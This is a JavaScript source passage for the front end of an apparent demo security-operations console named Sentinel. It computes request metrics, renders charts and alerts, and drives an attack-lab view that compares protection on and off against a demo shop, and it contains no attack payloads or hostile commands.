// Sentinel SOC console. Every number on every view is computed here from the
// event list the edge streams over the WebSocket; nothing is hard-coded.
import { ATTACKS, PRESETS, buildPlan, runPlan } from './attacks.js';
import { EXPLAIN, samplePayloads } from './explain.js';
import { registerTools } from './tools.js';
import { registerAnalyst } from './analyst.js';
import { registerForensics } from './forensics.js';
import { registerAnatomy } from './anatomy.js';
import { eventPackets, SERVER_V4, SERVER_V6 } from './packet.js';

const S = { events: [], actions: [], alerts: [], brain: { incidents: [] }, run: null, engine: null, policy: null, me: null, sent: {}, edge: {}, runner: null, ws: null, sel: null };
const $ = (s, el = document) => el.querySelector(s);
const esc = s => String(s ?? '').replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
const fmt = n => Number(n).toLocaleString('en-US');
const pct = (a, b) => b ? (100 * a / b).toFixed(1) + '%' : '—';
const t = ts => new Date(ts).toISOString().slice(11, 19);
const rel = ts => S.run ? ((ts - S.run.started) / 1000).toFixed(1) + 's' : '';
const api = (p, body) => fetch(p, { method: body ? 'POST' : 'GET', headers: body ? { 'content-type': 'application/json' } : {}, body: body && JSON.stringify(body), credentials: 'same-origin' });

// ---------- classification ----------
export function stageOf(e) {
  if (e.attack) return e.attack;
  if (e.role === 'user') return 'users';
  return 'external';
}

function metrics(evs = S.events) {
  const m = { total: evs.length, allowed: 0, blocked: 0, dropped: 0, challenged: 0, compromised: 0, attack: 0, attackReached: 0, users: 0, usersBlocked: 0, srcs: new Set(), attackSrcs: new Set(), stages: {} };
  for (const e of evs) {
    m[e.verdict]++;
    if (e.compromised) m.compromised++;
    const st = stageOf(e);
    const g = m.stages[st] ??= { sent: 0, allowed: 0, blocked: 0, dropped: 0, challenged: 0, compromised: 0, would_block: 0 };
    g.sent++; g[e.verdict]++; if (e.compromised) g.compromised++; if (e.would_block) g.would_block++;
    m.srcs.add(e.src);
    if (e.role === 'user') { m.users++; if (e.verdict !== 'allowed') m.usersBlocked++; }
    else { m.attack++; m.attackSrcs.add(e.src); if (e.verdict === 'allowed') m.attackReached++; }
  }
  m.stopped = m.blocked + m.dropped + m.challenged;
  return m;
}

// ---------- connection ----------
async function start() {
  const me = await api('/api/me');
  if (!me.ok) { location.replace('/'); return; }
  S.me = await me.json();
  $('#who').innerHTML = `Signed in as <b>${esc(S.me.user)}</b><br><span class="faint">${esc(S.me.role)} · ${esc(S.me.tier)} tier</span>`;
  $('#logout').onclick = async e => { e.preventDefault(); await api('/api/logout'); location.replace('/'); };
  connect();
  window.addEventListener('hashchange', render);
  render();
}

function connect() {
  const ws = new WebSocket((location.protocol === 'https:' ? 'wss://' : 'ws://') + location.host + '/api/live');
  S.ws = ws;
  ws.onopen = () => { $('#c-live').innerHTML = '<span class="dot"></span>live'; };
  ws.onclose = () => { $('#c-live').innerHTML = '<span class="dot off"></span>reconnecting'; setTimeout(connect, 2000); };
  ws.onmessage = m => onMsg(JSON.parse(m.data));
  clearInterval(S.ping); S.ping = setInterval(() => ws.readyState === 1 && ws.send('ping'), 20000);
}

let renderQueued = false;
function soon() { if (!renderQueued) { renderQueued = true; requestAnimationFrame(() => { renderQueued = false; update(); }); } }

// When a run with protection OFF ends, the edge restores protection and sets
// run.restored; the run itself was still an OFF run, so report it as one.
const runMode = r => r && (r.mode === 'monitor' || r.restored) ? 'monitor' : 'protect';
function normRun(r) { return r ? { ...r, mode: runMode(r) } : r; }
function onMsg(m) {
  if (m.run) m.run = normRun(m.run);
  if (m.t === 'init') {
    Object.assign(S, { events: m.events, actions: m.actions, alerts: m.alerts, brain: m.brain, run: m.run, engine: m.engine, policy: m.policy });
    chips(); render(); return;
  }
  if (m.t === 'ev') { S.events.push(m.ev); if (S.events.length > 6000) S.events.shift(); soon(); }
  if (m.t === 'act') { S.actions.push(m.a); soon(); }
  if (m.t === 'brain') { S.brain = m.brain; chips(); soon(); }
  if (m.t === 'run') { S.run = m.run; chips(); soon(); }
  if (m.t === 'alert') { S.alerts.push(m.alert); notify(m.alert); soon(); }
  if (m.t === 'case') { const i = (S.cases ||= []).findIndex(c => c.id === m.c.id); if (i >= 0) S.cases[i] = m.c; else S.cases.push(m.c); soon(); }
}

function chips() {
  if (S.run) $('#c-run').innerHTML = `run <b>${esc(S.run.id)}</b>`;
  $('#c-mode').innerHTML = S.brain.monitor ? '<span class="pill warn">monitor-only</span>' : 'brain <b>autonomous</b>';
  if (S.engine) $('#c-engine').innerHTML = `engine <b>${esc(S.engine.version)}</b> · 4 analysers + ${S.engine.rules} rules`;
  $('#n-inc').textContent = (S.brain.incidents || []).length;
  $('#n-al').textContent = S.alerts.length;
}

// ---------- notifications ----------
let audio;
function beep(tier) {
  try {
    audio ??= new AudioContext();
    const o = audio.createOscillator(), g = audio.createGain();
    o.frequency.value = tier === 'P1' ? 880 : 660; o.type = 'sine';
    g.gain.setValueAtTime(0.0001, audio.currentTime); g.gain.exponentialRampToValueAtTime(0.12, audio.currentTime + 0.02); g.gain.exponentialRampToValueAtTime(0.0001, audio.currentTime + 0.35);
    o.connect(g).connect(audio.destination); o.start(); o.stop(audio.currentTime + 0.4);
  } catch { /* audio blocked until user gesture */ }
}
function notify(al) {
  const el = document.createElement('div');
  el.className = 'toast ' + al.tier;
  el.innerHTML = `<b>${esc(al.title)}</b><span class="muted">${esc(al.lines[2] || al.lines[1] || '')}</span>`;
  $('#toasts').prepend(el);
  setTimeout(() => el.remove(), 9000);
  if (al.tier === 'P1' || al.tier === 'P2') beep(al.tier);
  if ('Notification' in window && Notification.permission === 'granted' && document.hidden !== false) {
    try { new Notification(al.title, { body: al.lines.slice(1, 4).join('\n'), icon: '/assets/logo.svg', tag: al.incident + al.kind }); } catch { /* ignore */ }
  }
}

// ---------- router ----------
const VIEWS = {
  live: ['Attack lab', viewLive], incidents: ['Incidents', viewIncidents], brain: ['Response brain', viewBrain], alerts: ['SOC alerts', viewAlerts],
  analyser: ['Protocol analyser', viewAnalyser], hunt: ['Threat hunt', viewHunt], lab: ['Rule lab', viewLab], evidence: ['Evidence & export', viewEvidence],
  downloads: ['Downloads & plans', viewDownloads], about: ['How this demo works', viewAbout], report: ['Run report', viewReport],
};
const CTX = () => ({ S, $, esc, fmt, pct, t, rel, api, metrics, stageOf, evRow, kpis, trafficChart, legend, alertHTML, attackName, attackById, ATTACKS, soon });
registerTools(VIEWS, CTX);
registerAnalyst(VIEWS, CTX);
registerForensics(VIEWS, CTX);
registerAnatomy(VIEWS, CTX);
// Test hook: lets the headless-browser checks load a recorded run without a live edge.
window.__sentinel = { S, soon, render: () => render() };
let current = null;
function route() { const h = location.hash.replace(/^#\//, '').split('/'); return { v: VIEWS[h[0]] ? h[0] : 'live', arg: decodeURIComponent(h[1] || '') }; }
function render() {
  const r = route();
  for (const a of document.querySelectorAll('#nav a')) a.classList.toggle('on', a.dataset.v === r.v);
  $('#title').textContent = VIEWS[r.v][0];
  current = VIEWS[r.v][1](r.arg) || {};
  update();
}
function update() { if (current && current.update) current.update(); }

// ---------- shared widgets ----------
function kpis(m) {
  return `
  <div class="panel kpi"><div class="l">Requests inspected</div><div class="v">${fmt(m.total)}</div><div class="s">${fmt(m.srcs.size)} source addresses</div></div>
  <div class="panel kpi alert"><div class="l">Attack requests stopped</div><div class="v">${fmt(m.stopped)}</div><div class="s">${pct(m.stopped, m.attack)} of ${fmt(m.attack)} attack requests</div></div>
  <div class="panel kpi"><div class="l">Blocked inline (signatures)</div><div class="v">${fmt(m.blocked)}</div><div class="s">engine verdict on the request</div></div>
  <div class="panel kpi acc"><div class="l">Stopped by brain decisions</div><div class="v">${fmt(m.dropped + m.challenged)}</div><div class="s">${fmt(m.dropped)} dropped · ${fmt(m.challenged)} challenged</div></div>
  <div class="panel kpi amber"><div class="l">Attack requests that reached the app</div><div class="v">${fmt(m.attackReached)}</div><div class="s">${fmt(m.compromised)} compromised the app</div></div>
  <div class="panel kpi good"><div class="l">Real-user requests blocked</div><div class="v">${fmt(m.usersBlocked)}</div><div class="s">of ${fmt(m.users)} · false-positive rate ${pct(m.usersBlocked, m.users)}</div></div>`;
}

const COLORS = { allowed: '#2f8f5b', blocked: '#f43f5e', dropped: '#db2777', challenged: '#f59e0b' };
function trafficChart(evs, acts, w = 900, h = 220) {
  if (!evs.length) return `<div class="empty">No traffic yet in this run. Press <b>Launch attack</b> or send a request to <code>/shop</code>.</div>`;
  const t0 = S.run ? S.run.started : evs[0].ts;
  const end = Math.max(evs[evs.length - 1].ts, t0 + 30_000);
  const secs = Math.ceil((end - t0) / 1000) + 1;
  const buckets = Array.from({ length: secs }, () => ({ allowed: 0, blocked: 0, dropped: 0, challenged: 0 }));
  for (const e of evs) { const i = Math.floor((e.ts - t0) / 1000); if (i >= 0 && i < secs) buckets[i][e.verdict]++; }
  const max = Math.max(4, ...buckets.map(b => b.allowed + b.blocked + b.dropped + b.challenged));
  const L = 34, B = 22, W = w - L - 8, H = h - B - 10;
  const bw = W / secs;
  let bars = '';
  buckets.forEach((b, i) => {
    let y = H + 10;
    for (const k of ['allowed', 'blocked', 'dropped', 'challenged']) {
      if (!b[k]) continue;
      const hh = b[k] / max * H; y -= hh;
      bars += `<rect x="${(L + i * bw + 0.5).toFixed(1)}" y="${y.toFixed(1)}" width="${Math.max(1, bw - 1).toFixed(1)}" height="${hh.toFixed(1)}" fill="${COLORS[k]}"/>`;
    }
  });
  const ticks = [0, Math.round(max / 2), max].map(v => `<text x="${L - 6}" y="${(H + 10 - v / max * H + 4).toFixed(1)}" text-anchor="end" fill="#56647a" font-size="10">${v}</text><line x1="${L}" x2="${L + W}" y1="${(H + 10 - v / max * H).toFixed(1)}" y2="${(H + 10 - v / max * H).toFixed(1)}" stroke="#152030"/>`).join('');
  const step = secs > 120 ? 30 : secs > 60 ? 15 : 10;
  let xt = '';
  for (let s = 0; s < secs; s += step) xt += `<text x="${(L + s * bw).toFixed(1)}" y="${h - 6}" fill="#56647a" font-size="10">${s}s</text>`;
  let marks = '', lastX = -1e9, row = 0;
  for (const a of acts.filter(a => ['block-ip', 'challenge-fp', 'block-net', 'watch'].includes(a.kind))) {
    const x = L + (a.ts - t0) / 1000 * bw;
    if (x < L || x > L + W) continue;
    row = x - lastX < 150 ? row + 1 : 0; lastX = x;
    const c = a.tier === 'P1' ? '#f43f5e' : a.tier === 'P2' ? '#f59e0b' : '#38bdf8';
    marks += `<line x1="${x.toFixed(1)}" x2="${x.toFixed(1)}" y1="10" y2="${H + 10}" stroke="${c}" stroke-dasharray="3 3"/><text x="${(x + 4).toFixed(1)}" y="${20 + row * 12}" fill="${c}" font-size="10">${esc(a.kind)} ${esc(a.target.length > 16 ? a.target.slice(0, 16) + '…' : a.target)}</text>`;
  }
  return `<svg class="chart" viewBox="0 0 ${w} ${h}" preserveAspectRatio="none">${ticks}${bars}${marks}${xt}</svg>`;
}
const legend = `<div class="legend"><span><i style="background:${COLORS.allowed}"></i>allowed</span><span><i style="background:${COLORS.blocked}"></i>blocked inline</span><span><i style="background:${COLORS.dropped}"></i>dropped by brain block</span><span><i style="background:${COLORS.challenged}"></i>challenged by brain</span><span><i style="background:none;border:1px dashed #f43f5e"></i>brain action</span></div>`;

function evRow(e) {
  return `<tr data-seq="${e.seq}"><td class="mono faint">${rel(e.ts)}</td><td class="mono">${esc(e.src)}</td><td><span class="pill ${e.role === 'user' ? 'ok' : e.role === 'external' ? 'info' : 'mute'}">${esc(attackName(stageOf(e)))}</span></td><td class="mono trunc" title="${esc(e.method + ' ' + e.path)}">${esc(e.method)} ${esc(e.path)}</td><td class="mono">${e.status}</td><td class="v-${e.verdict}">${e.verdict}${e.compromised ? ' <span class="pill bad">compromised</span>' : ''}</td><td class="mono faint">${esc((e.rules || []).slice(0, 3).join(' '))}</td></tr>`;
}

function alertHTML(al, withApprove) {
  return `<div class="alert ${al.tier}"><div class="h"><span class="pill ${al.tier.toLowerCase()}">${al.tier}</span><span class="grow">${esc(al.title.replace(/^\[P\d\]\s*/, ''))}</span><span class="faint mono">${t(al.ts)}</span></div><pre>${esc(al.lines.join('\n'))}</pre>${withApprove && al.needsApproval ? approveBtn(al.action, al.kind) : ''}</div>`;
}
function approveBtn(id, kind) {
  const patch = kind === 'recommend-patch';
  const rec = S.actions.find(a => a.id === id);
  const done = patch ? (S.brain.patches || []).some(p => p.action === id && p.active) : S.actions.some(a => a.kind === 'block-net' && a.evidence && a.evidence.some(x => x.includes('#' + id)));
  return done ? '<div style="margin-top:8px"><span class="pill ok">approved</span></div>' : `<div style="margin-top:8px;display:flex;gap:8px"><button class="btn small primary" data-approve="${id}">${patch ? 'Approve virtual patch ' + esc(rec ? rec.target : '') : 'Approve network block'}</button><span class="faint" style="font-size:11.5px;align-self:center">${patch ? 'Guardrail: too little benign traffic learned for the brain to act alone' : 'Guardrail: wider than one address needs a human'}</span></div>`;
}
document.addEventListener('click', async e => {
  const b = e.target.closest('[data-approve]');
  if (!b) return;
  b.disabled = true;
  const r = await api('/api/approve', { id: Number(b.dataset.approve) });
  if (!r.ok) { b.disabled = false; alert((await r.json()).error); }
});

// ---------- views ----------
// ---------- attack lab (live view) ----------
const SEL_KEY = 'sentinel.lab.sel';
function loadSel() { try { const v = JSON.parse(localStorage.getItem(SEL_KEY)); if (Array.isArray(v)) return v; } catch { /* storage blocked */ } return PRESETS[0].attacks.slice(); }
function saveSel(v) { try { localStorage.setItem(SEL_KEY, JSON.stringify(v)); } catch { /* storage blocked */ } }
const LAB = { sel: loadSel(), mode: 'protect', term: { who: 'attacks', out: 'all', decoded: true, follow: true } };
const attackById = id => ATTACKS.find(a => a.id === id);
const attackName = id => id === 'users' ? 'Real users' : id === 'external' ? 'You (curl)' : (attackById(id) || { name: id }).name;

function attackStatus(g, running) {
  if (!g || !g.sent) return running ? '<span class="pill mute">queued</span>' : '';
  if (g.compromised) return `<span class="pill bad">BREACHED ×${g.compromised}</span>`;
  if (g.would_block && !g.compromised) return '<span class="pill warn">would block</span>';
  const stopped = g.blocked + g.dropped + g.challenged;
  if (stopped && g.allowed === 0) return '<span class="pill ok">STOPPED</span>';
  if (stopped) return `<span class="pill ok">STOPPED</span> <span class="pill mute">${g.allowed} reached app, none succeeded</span>`;
  return running ? '<span class="pill info">in progress</span>' : '<span class="pill mute">no effect</span>';
}

// The latest result per attack and per protection mode, so the lab can put
// "protection OFF" next to "protection ON" after both have been run. Each run
// resets the event log, so this snapshot is the only record across runs.
const HIST_KEY = 'sentinel.lab.hist';
LAB.hist = (() => { try { return JSON.parse(localStorage.getItem(HIST_KEY)) || {}; } catch { return {}; } })();
function snapshotRun(mode, ids) {
  const m = metrics();
  for (const id of ids) {
    const g = m.stages[id];
    if (!g || !g.sent) continue;
    (LAB.hist[id] ||= {})[mode] = { sent: g.sent, stopped: g.blocked + g.dropped + g.challenged, reached: g.allowed, breached: g.compromised, would: g.would_block, edge: S.edge[id] || 0, ts: Date.now() };
  }
  try { localStorage.setItem(HIST_KEY, JSON.stringify(LAB.hist)); } catch { /* storage blocked */ }
}
const isLive = () => Boolean(S.runner) || Boolean(S.run && S.run.active);
// What the pipeline, trace and verdict describe: the current run's attacks once
// a run exists, otherwise the selection waiting to be launched.
function labScope() {
  const runIds = S.run && S.run.attacks && S.run.attacks.length ? S.run.attacks : null;
  return { ids: runIds || LAB.sel, mode: runIds ? S.run.mode : LAB.mode, fromRun: Boolean(runIds) };
}
function scopeEvents(ids) { return S.events.filter(e => e.role !== 'user' && ids.includes(stageOf(e))); }
function actionsFor(evs) {
  return S.actions.filter(a => a.kind !== 'expired' && a.kind !== 'contained' && evs.some(e => e.src === a.target || e.fp === a.target || ('account:' + (e.account || '')) === a.target));
}

function histBadges(id) {
  const h = LAB.hist[id] || {};
  const off = h.monitor ? `<span class="lab-h bad" title="Last run with protection OFF">OFF · ${h.monitor.breached ? h.monitor.breached + ' breached' : h.monitor.reached + ' got in'}</span>` : '';
  const on = h.protect ? `<span class="lab-h ${h.protect.breached ? 'bad' : 'ok'}" title="Last run with protection ON">ON · ${h.protect.breached ? h.protect.breached + ' breached' : h.protect.stopped + '/' + h.protect.sent + ' stopped'}</span>` : '';
  return off + on;
}

function briefHTML() {
  if (!LAB.sel.length) return `<div class="empty">Choose an attack on the left.</div>`;
  if (LAB.sel.length > 1) {
    const preset = PRESETS.find(p => p.attacks.length === LAB.sel.length && p.attacks.every(x => LAB.sel.includes(x)));
    return `<div class="lab-eyebrow">Scenario${preset ? ' · preset' : ''}</div><h3 class="lab-title">${esc(preset ? preset.name : LAB.sel.length + ' attacks together')}</h3>
      <p class="muted">These run one after another against the shop while eight real shoppers keep browsing. The pipeline below shows each one being handled.</p>
      <div class="lab-chips">${LAB.sel.map(id => `<button class="lab-chip" data-only="${esc(id)}">${esc(attackName(id))}<span>${attackById(id) ? attackById(id).gen().length : 0} req</span></button>`).join('')}</div>`;
  }
  const a = attackById(LAB.sel[0]);
  if (!a) return '';
  const x = EXPLAIN[a.id] || {};
  return `<div class="lab-eyebrow">${esc(a.group)} · ${esc(a.tool)}</div>
    <h3 class="lab-title">${esc(a.name)}</h3>
    <div class="lab-tags"><span class="pill mute">OWASP ${esc(a.owasp)}</span><span class="pill info">ATT&amp;CK ${esc(a.attack)}</span>${a.oat ? `<span class="pill warn">${esc(a.oat)}</span>` : ''}<span class="pill mute">${a.gen().length} requests</span><span class="pill mute mono">${esc(a.target)}</span></div>
    <div class="lab-3">
      <div><b class="k-acc">How it works</b><p>${esc(x.how || a.desc)}</p></div>
      <div><b class="k-bad">If it succeeds</b><p>${esc(x.impact || a.desc)}</p></div>
      <div><b class="k-good">Sentinel's defence</b><p>${esc(a.expect)}</p></div>
    </div>
    <details class="lab-sample"><summary>Sample requests this attack sends</summary><pre class="mono">${samplePayloads(a).map(esc).join('\n')}</pre></details>
    <a class="btn small" href="#/anatomy/${esc(a.id)}">Step through it one request at a time →</a>`;
}

function pipelineHTML() {
  const { ids, mode } = labScope();
  const evs = scopeEvents(ids);
  const off = mode === 'monitor';
  const live = isLive();
  const count = f => evs.filter(f).length;
  const edge = ids.reduce((s, id) => s + (S.edge[id] || 0), 0);
  const sent = Math.max(ids.reduce((s, id) => s + (S.sent[id] || 0), 0), evs.length + edge);
  const blocked = count(e => e.verdict === 'blocked'), dropped = count(e => e.verdict === 'dropped'), chal = count(e => e.verdict === 'challenged');
  const matched = count(e => (e.rules || []).length), would = count(e => e.would_block);
  const reached = count(e => e.verdict === 'allowed'), breached = count(e => e.compromised);
  const acts = actionsFor(evs);
  const srcs = new Set(evs.map(e => e.src)).size;
  const node = (cls, step, title, v, unit, sub) => `<div class="lab-node ${cls ? 'is-' + cls : ''}"><div class="lab-step">${step}</div><div class="lab-nt">${title}</div><div class="lab-nv">${v}<small>${unit}</small></div><div class="lab-ns">${sub}</div></div>`;
  const arrow = (flow, bad) => `<div class="lab-arrow${flow ? ' flow' : ''}${bad ? ' bad' : ''}"><i></i></div>`;
  const has = evs.length > 0;
  return `<div class="lab-pipe">
    ${node(has ? 'on' : '', '01', 'Attacker', fmt(sent), 'requests', has ? `${srcs} source address${srcs === 1 ? '' : 'es'}` : 'waiting to launch')}
    ${arrow(live && has)}
    ${node(edge ? 'stop' : has ? 'on' : '', '02', 'Cloudflare edge', fmt(edge), 'answered', edge ? 'stopped by managed rules before Sentinel' : 'managed rules, then forwarded')}
    ${arrow(live && has)}
    ${node(off ? (would ? 'warn' : has ? 'on' : '') : blocked ? 'stop' : has ? 'on' : '', '03', 'Sentinel engine', fmt(matched), 'signature hits', off ? `monitor only: ${fmt(would)} would be blocked` : `${fmt(blocked)} blocked inline (HTTP 403)`)}
    ${arrow(live && has)}
    ${node(off ? (acts.length ? 'warn' : has ? 'on' : '') : acts.length || dropped || chal ? 'stop' : has ? 'on' : '', '04', 'Response brain', fmt(acts.length), 'decisions', off ? 'decides, but cannot enforce' : `${fmt(dropped)} dropped · ${fmt(chal)} challenged`)}
    ${arrow(live && reached > 0, breached > 0)}
    ${node(breached ? 'breach' : has && !reached ? 'safe' : reached ? 'on' : '', '05', 'NovaGear shop', fmt(reached), 'reached the app', breached ? `<b>${fmt(breached)} BREACHED</b>` : has && !reached ? 'nothing got through' : has ? 'reached, no effect' : 'origin behind Sentinel')}
  </div>`;
}

function verdictHTML() {
  const { ids, mode, fromRun } = labScope();
  const evs = scopeEvents(ids);
  const off = mode === 'monitor';
  const names = ids.map(attackName);
  const what = names.length > 2 ? `${names.length} attacks` : names.join(' + ') || 'No attack selected';
  if (!fromRun || !evs.length) return `<span class="lab-dot idle"></span><b>${esc(what)}</b><span class="muted"> · ready · protection ${off ? 'OFF' : 'ON'}</span>`;
  const breached = evs.filter(e => e.compromised).length;
  const stopped = evs.filter(e => e.verdict !== 'allowed').length;
  const live = isLive();
  const tail = live ? 'running' : S.run.restored ? 'finished, protection restored' : 'finished';
  if (breached) return `<span class="lab-dot bad"></span><b>${esc(what)}</b><span> · ${tail} · protection ${off ? 'OFF' : 'ON'} · <span class="k-bad">the shop was breached ${fmt(breached)} time${breached === 1 ? '' : 's'}</span></span>`;
  return `<span class="lab-dot ${live ? 'live' : 'ok'}"></span><b>${esc(what)}</b><span> · ${tail} · protection ${off ? 'OFF' : 'ON'} · <span class="k-good">${fmt(stopped)} of ${fmt(evs.length)} attack requests stopped, shop not breached</span></span>`;
}

function traceHTML() {
  const { ids } = labScope();
  const evs = scopeEvents(ids);
  const e = LAB.pin ? evs.find(x => x.seq === LAB.pin) || evs[evs.length - 1] : evs[evs.length - 1];
  if (!e) return `<div class="empty">Each request the attack sends is traced here: what arrived, which rule matched, what was decided, and what the shop did.</div>`;
  const [k, label] = outcomeOf(e);
  const act = actionsFor([e]).filter(a => a.ts <= e.ts + 5000).pop();
  const stopped = ['block', 'drop', 'chal'].includes(k);
  const step = (cls, n, title, body) => `<li class="is-${cls}"><span class="lab-tn">${n}</span><div><b>${title}</b><div class="lab-tb">${body}</div></div></li>`;
  const rules = (e.rules || []).slice(0, 4).join(', ');
  return `<div class="lab-trace-h"><span class="t-badge ${k}">${esc(label)}</span><span class="mono faint">${rel(e.ts)} · seq ${e.seq}</span><div class="grow"></div>
      <button class="btn small" data-tr="prev">◀</button><button class="btn small" data-tr="next">▶</button><button class="btn small" data-tr="live"${LAB.pin ? '' : ' disabled'}>latest</button></div>
    <ol class="lab-trace">
      ${step('on', 1, 'Request arrives', `<span class="mono">${esc(e.src)}</span> (${esc(attackName(stageOf(e)))})<div class="mono lab-req"><b>${esc(e.method)}</b> ${readablePath(e.path, true)}</div>`)}
      ${step(rules ? (e.verdict === 'blocked' ? 'stop' : 'warn') : e.verdict === 'dropped' || e.verdict === 'challenged' ? 'stop' : 'on', 2, 'Engine inspects it', !rules && (e.verdict === 'dropped' || e.verdict === 'challenged') ? 'Skipped. The brain had already acted on this client, so the request was stopped before signature matching.' : rules ? `Matched rule${(e.rules || []).length > 1 ? 's' : ''} <span class="mono">${esc(rules)}</span>${(e.cats || []).length ? ` · ${esc(e.cats.join(', '))}` : ''}` : 'Normalised and decoded the way the backend would read it; no signature matched.')}
      ${step(stopped ? 'stop' : e.would_block ? 'warn' : 'on', 3, 'Verdict', e.verdict === 'blocked' ? 'Blocked inline with HTTP 403. The request never reaches the shop.' : e.verdict === 'dropped' ? 'Dropped: the brain had already blocked this source.' : e.verdict === 'challenged' ? 'Challenged: the brain requires a browser check before anything else from this client.' : e.would_block ? 'Protection is OFF, so the engine only logs "would block" and forwards the request.' : 'Allowed and forwarded to the shop.')}
      ${step(act ? 'stop' : 'idle', 4, 'Brain', act ? `<b>${esc(act.kind)}</b> <span class="mono">${esc(act.target)}</span> · ${esc(act.tier)}${act.confidence ? ` · confidence ${act.confidence.toFixed(2)}` : ''}<div class="faint">${esc(act.reason)}</div>` : 'No decision about this source yet. The brain correlates evidence across requests before acting.')}
      ${step(e.compromised ? 'breach' : stopped ? 'safe' : 'on', 5, 'Shop', e.compromised ? `<b class="k-bad">Breached:</b> ${esc(e.compromised)}` : stopped ? 'Untouched. The request was stopped before it reached the shop.' : `Answered ${e.status}. The payload had no effect.`)}
    </ol>`;
}

function compareHTML() {
  const id = LAB.sel.length === 1 ? LAB.sel[0] : null;
  if (!id) return `<div class="empty">Choose a single attack to compare protection OFF and ON.</div>`;
  const h = LAB.hist[id] || {};
  const col = (mode, label) => {
    const r = h[mode];
    if (!r) return `<div class="lab-cmp-c none"><div class="lab-cmp-l">${label}</div><div class="muted">Not run yet. Set protection ${mode === 'monitor' ? 'OFF' : 'ON'} and run.</div></div>`;
    return `<div class="lab-cmp-c ${r.breached ? 'bad' : 'ok'}"><div class="lab-cmp-l">${label}</div>
      <div class="lab-cmp-big">${r.breached ? fmt(r.breached) + ' breached' : fmt(r.stopped) + ' / ' + fmt(r.sent) + ' stopped'}</div>
      <div class="lab-cmp-g"><span>sent <b>${fmt(r.sent)}</b></span><span>stopped <b>${fmt(r.stopped)}</b></span><span>reached shop <b>${fmt(r.reached)}</b></span><span>${mode === 'monitor' ? 'would block' : 'edge'} <b>${fmt(mode === 'monitor' ? r.would : r.edge)}</b></span></div>
      <div class="faint" style="font-size:11px">${new Date(r.ts).toLocaleString()}</div></div>`;
  };
  return `<div class="lab-cmp">${col('monitor', 'Protection OFF')}${col('protect', 'Protection ON')}</div>`;
}

function viewLive() {
  const v = $('#view');
  const groups = [...new Set(ATTACKS.map(a => a.group))];
  v.innerHTML = `
  <div class="lab-hero">
    <div class="grow"><div class="lab-eyebrow">Attack lab</div>
      <h2>Run a real attack and see what Sentinel does with every request</h2>
      <p>Choose an attack, set protection ON or OFF, and run it. Its HTTP requests go through Sentinel to the NovaGear shop while eight real shoppers keep browsing. With protection OFF the shop gets breached. With it ON, the engine and the brain stop the attack.</p></div>
    <button class="btn small" id="notif">Enable desktop alerts</button>
  </div>
  <div class="lab-status panel" id="lab-verdict"></div>
  <div class="lab-grid">
    <aside class="panel lab-rail">
      <header><h3><span class="lab-num">1</span>Choose an attack</h3></header>
      <div class="pad" style="padding-bottom:6px"><input class="in" id="lab-q" placeholder="Filter attacks or tools…" autocomplete="off">
        <div class="lab-presets">${PRESETS.map(p => `<button class="lab-chip" data-preset="${p.id}">${esc(p.name)}</button>`).join('')}</div></div>
      <div class="lab-list" id="lab-list">${groups.map(g => `<div class="lab-g" data-g="${esc(g)}"><div class="lab-gl">${esc(g)}</div>${ATTACKS.filter(a => a.group === g).map(a => `
        <div class="lab-item" data-id="${a.id}" data-q="${esc((a.name + ' ' + a.tool + ' ' + g + ' ' + a.owasp).toLowerCase())}" role="button" tabindex="0">
          <div class="grow"><div class="lab-in">${esc(a.name)}</div><div class="lab-it">${esc(a.tool)}</div><div class="lab-hb" data-hist="${a.id}">${histBadges(a.id)}</div></div>
          <button class="lab-add" data-add="${a.id}" title="Add to a combined run">+</button>
        </div>`).join('')}</div>`).join('')}</div>
    </aside>
    <div class="lab-main">
      <div class="panel"><div class="pad" id="lab-brief"></div></div>
      <div class="panel lab-ctl">
        <div class="lab-ctl-c"><h3><span class="lab-num">2</span>Set protection</h3>
          <div class="lab-switch" id="mode">
            <button data-m="protect"><b>Protection ON</b><span>The engine blocks, the brain decides and enforces. The shop stays safe.</span></button>
            <button data-m="monitor"><b>Protection OFF</b><span>Monitor only. The engine logs what it would block and the shop gets breached.</span></button>
          </div></div>
        <div class="lab-ctl-c lab-go"><h3><span class="lab-num">3</span>Run</h3>
          <button class="btn primary" id="launch">Run attack</button>
          <div class="faint" id="launch-note"></div></div>
      </div>
      <div class="panel"><header><h3><span class="lab-num">4</span>Watch the defence pipeline</h3><div class="grow"></div><span class="hint" id="runinfo"></span></header><div class="pad" id="lab-pipe"></div></div>
      <div class="grid g2">
        <div class="panel"><header><h3>Request trace</h3><div class="grow"></div><span class="hint">one request, start to finish</span></header><div class="pad" id="lab-trace"></div></div>
        <div class="panel"><header><h3>Protection OFF vs ON</h3><div class="grow"></div><span class="hint">latest run of each</span></header><div class="pad" id="lab-cmp"></div></div>
      </div>
    </div>
  </div>
  <div class="grid g6" style="margin-top:16px" id="kpis"></div>
  <div class="grid g31" style="margin-top:16px">
    <div class="panel"><header class="lab-tabsh"><div class="tabs" id="lab-tabs">
        <button data-tab="term" class="on">Live feed</button><button data-tab="results">Results</button><button data-tab="chart">Traffic</button><button data-tab="acts">Brain decisions</button><button data-tab="diy">Try it yourself</button></div>
        <div class="grow"></div><span class="hint" id="term-count"></span></header>
      <div data-pane="term">
        <div class="term-bar">
          <div class="term-row"><span class="term-l">Show</span><div class="term-chips" id="term-who"></div></div>
          <div class="term-row"><span class="term-l">Outcome</span><div class="term-chips" id="term-out"></div><div class="grow"></div>
            <label class="term-opt"><input type="checkbox" id="term-dec" checked> readable payloads</label>
            <label class="term-opt"><input type="checkbox" id="term-follow" checked> follow</label></div>
        </div>
        <div id="term" class="term"></div></div>
      <div data-pane="results" hidden><div class="scroll"><table class="t"><thead><tr><th>Attack</th><th class="n">Sent</th><th class="n">Blocked</th><th class="n">Dropped</th><th class="n">Challenged</th><th class="n">Reached app</th><th class="n">Breached</th><th>First stop</th><th>Outcome</th></tr></thead><tbody id="results"></tbody></table></div></div>
      <div data-pane="chart" hidden><div class="pad"><div class="hint" id="chart-h" style="margin-bottom:6px"></div><div id="chart"></div><div style="margin-top:8px">${legend}</div></div></div>
      <div data-pane="acts" hidden><div class="scroll" style="max-height:340px"><table class="t"><thead><tr><th>t</th><th>Tier</th><th>Decision</th><th>Target</th><th>Confidence</th><th>Why</th></tr></thead><tbody id="acts"></tbody></table></div></div>
      <div data-pane="diy" hidden><div class="pad">
        <p class="muted" style="margin-top:0">Requests you send use your real IP address and appear in the feed as <span class="pill info">You (curl)</span>. Keep attacking and the brain blocks your IP for an hour.</p>
